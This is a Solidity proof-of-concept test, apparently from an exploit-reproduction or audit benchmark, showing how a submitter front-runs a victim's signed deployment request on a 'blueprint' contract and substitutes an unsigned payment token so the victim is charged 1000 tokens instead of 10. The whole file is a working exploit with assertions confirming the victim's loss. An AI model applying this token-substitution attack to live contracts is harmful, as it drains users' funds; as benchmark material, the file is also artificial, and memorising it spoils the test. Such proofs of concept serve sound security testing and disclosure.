// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L11_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    uint256 constant VICTIM_PK = 0xB0B;
    uint256 constant CHEAP_COST = 10e18;
    uint256 constant EXPENSIVE_COST = 1000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("cond_front_run", 1);

        address victim = vm.addr(VICTIM_PK);
        address observer = address(0x0B5E);
        address submitter = address(0x5AB);
        MockERC20 expensive = new MockERC20();

        _setup(victim, address(expensive));
        _register(victim, submitter, address(expensive));
        _attack(victim, observer, submitter, address(expensive));
    }

    function _setup(address victim, address expensive) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(expensive);
        blueprint.setCreateAgentTokenCost(address(mockToken), CHEAP_COST);
        blueprint.setCreateAgentTokenCost(expensive, EXPENSIVE_COST);

        mockToken.mint(victim, 10_000e18);
        MockERC20(expensive).mint(victim, 10_000e18);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        MockERC20(expensive).approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _register(address victim, address submitter, address expensive) private {
        _victim(victim);
        _attacker(submitter);
        _protocol(address(blueprint));
        _measureToken(expensive);
    }

    function _attack(address victim, address observer, address submitter, address expensive) private {
        bytes32 pid = keccak256("attack-project");
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";

        bytes memory sig = _sign(pid, proposal, url);

        // Observer account observes the signed digest from the mempool.
        vm.prank(observer);
        blueprint.getRequestDeploymentDigest(pid, proposal, url);

        uint256 victimBefore = MockERC20(expensive).balanceOf(victim);

        // Submitter substitutes the unsigned tokenAddress with the expensive token.
        vm.prank(submitter);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, expensive, sig);

        uint256 victimAfter = MockERC20(expensive).balanceOf(victim);

        assertEq(victimBefore - victimAfter, EXPENSIVE_COST, "victim did not pay substituted expensive token");
        assertEq(MockERC20(expensive).balanceOf(FEE_WALLET), EXPENSIVE_COST, "fee not collected");
    }

    function _sign(bytes32 pid, string memory proposal, string memory url) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
